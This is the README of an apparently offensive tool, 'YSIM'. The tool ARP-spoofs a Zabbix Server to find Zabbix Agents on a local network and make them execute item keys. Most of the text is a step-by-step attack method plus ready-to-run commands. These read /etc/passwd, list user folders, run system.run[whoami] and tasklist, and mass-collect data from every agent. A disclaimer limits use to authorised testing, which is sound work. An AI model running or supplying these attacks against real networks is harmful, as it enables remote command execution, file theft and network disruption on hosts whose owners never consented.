YSIM
YSIM is a Layer-2 (ARP spoofing) attack and assessment tool targeting Zabbix Agent deployments.
It allows you to discover passive and active Zabbix Agents on a local network, intercept their communication with the Zabbix Server, and execute arbitrary Zabbix item keys — including system.run, vfs.file.contents, vfs.dir.get, and custom raw keys.

⚠️ Legal Disclaimer
This tool is provided for authorized security testing, red team engagements, and lab research only.
Using it against systems you do not own or have explicit written permission to test is illegal.
ARP spoofing disrupts network connectivity for affected hosts. You are solely responsible for your actions.

Features
🔍 Passive Agent Discovery — ARP-sweep a subnet and probe hosts on TCP/10050 for a valid Zabbix ZBXD response.

📡 Active Agent Discovery — Impersonate the Zabbix Server (TCP/10051) and collect hostnames from connecting active agents.

🎯 Targeted Passive Checks — Query a single passive agent with any item key.

🚀 Mass Active Mode — Serve malicious active-check configurations to all active agents and capture their responses.

🧰 Short Command Translation — Built-in helpers for common item keys:

ls <path> [depth] → vfs.dir.get[...]

cat <file> [-e encoding] → vfs.file.contents[...]

run [-e encoding] <command> → system.run[...] (Windows UTF-8 console wrapper)

raw <key> → pass a full item key as-is

💾 Result Export — Save output as JSON, CSV, or TXT (auto-detected by extension).

🔒 Clean ARP Restoration — Restores ARP tables per-host and via broadcast after the scan.

🧩 Self-Contained Server — No external daemons required; uses Scapy, iptables, and iproute2.

How It Works
Passive Agents (TCP/10050)
ARP-sweep the target subnet to map IP → MAC.

Send spoofed ARP Replies claiming that the Zabbix Server IP belongs to the attacker's MAC.

Open a raw TCP session to the agent (spoofing the server's source IP) and send a Zabbix ZBXD request with the chosen item key.

Capture the ZBXD response, reassemble TCP segments, and print/save the payload.

Restore ARP tables for all tested hosts.

Active Agents (TCP/10051)
Start a local TCP listener impersonating the Zabbix Server.

Add the real server IP as an interface alias (--redirect-all) or install an iptables REDIRECT rule.

Broadcast spoofed ARP so agents send server-bound traffic through the attacker.

On active checks, reply with a malicious configuration assigning the requested item key.

Receive collected data via agent data, print values, and clean up ARP/iptables.


Python dependencies:

bash
pip install scapy

Usage
Passive Agents (TCP/10050)
Discover passive agents in a subnet:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-passive 192.168.1.0/24
Run an item key on all discovered passive agents:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-passive 192.168.1.0/24 \
    -c "system.uname"
Query a single passive agent:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    -t 192.168.1.55 -c "vfs.file.contents[/etc/passwd]"
Use a short command:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "run whoami"
sudo python3 ysim.py -i eth0 -s 192.168.1.10 -t 192.168.1.55 -c "ls C:\\Users"
Active Agents (TCP/10051)
Discover active agents for 30 seconds:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --discover-active --redirect-all --scan-duration 30
Mass data collection from all active agents:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --active-mode --redirect-all \
    -c "vfs.dir.get[C:\\\\Users,,,,,0,,,,,]" \
    --scan-duration 30 -o results.json
Targeted single active agent:

bash
sudo python3 ysim.py -i eth0 -s 192.168.1.10 \
    --active-mode --agent-ip 192.168.1.77 --host "WIN-SERVER01" \
    -c "system.run[whoami]"
Short Commands
Short Command	Resulting Item Key
ls C:\Users	vfs.dir.get[C:\Users,,,,,0,,,,,]
ls /var/log 1	vfs.dir.get[/var/log,,,,,1,,,,,]
cat /etc/passwd	vfs.file.contents[/etc/passwd]
cat C:\log.txt -e cp1251	vfs.file.contents[C:\log.txt,cp1251]
run whoami	system.run["whoami"]
run -e cp1251 tasklist /v	system.run["cmd /c chcp 65001 > nul & tasklist /v"]
raw vfs.file.size[/etc/passwd]	vfs.file.size[/etc/passwd]
Full item keys containing [ are passed through unchanged.

CLI Reference
Flag	Description
-i, --interface	Network interface (eth0, wlan0, …) — required
-s, --spoofed-ip	Zabbix Server IP to impersonate — required
-c, --command	Item key or short command (default: system.uname)
-o, --output	Save results to JSON / CSV / TXT
--discover-passive CIDR	Passive agent discovery mode
--discover-active	Active agent discovery mode
--active-mode	Work with active agents (send commands)
-t, --target-ip	Single passive agent IP
--target-port	Passive agent port (default: 10050)
--source-port	Source TCP port for passive probes (random by default)
--timeout	TCP connect/capture timeout in seconds (default: 5.0)
--arp-delay	Delay after ARP spoof before opening TCP (default: 0.35)
--arp-scan-timeout	Timeout waiting for ARP replies (default: 2.0)
--redirect-all	Add server IP alias to interface + iptables mass redirect
--agent-ip	Active agent IP for a single check
--host	Active agent hostname in Zabbix
-p, --port	Local listener port (default: 10051)
--scan-duration	Scan duration in seconds; 0 = until Ctrl+C (default: 30)
--no-table	Print raw JSON without table formatting
-d, --debug	Verbose debug output

Network Cleanup & Safety
ARP entries are restored per-host (unicast) and globally (broadcast) at the end of every scan.
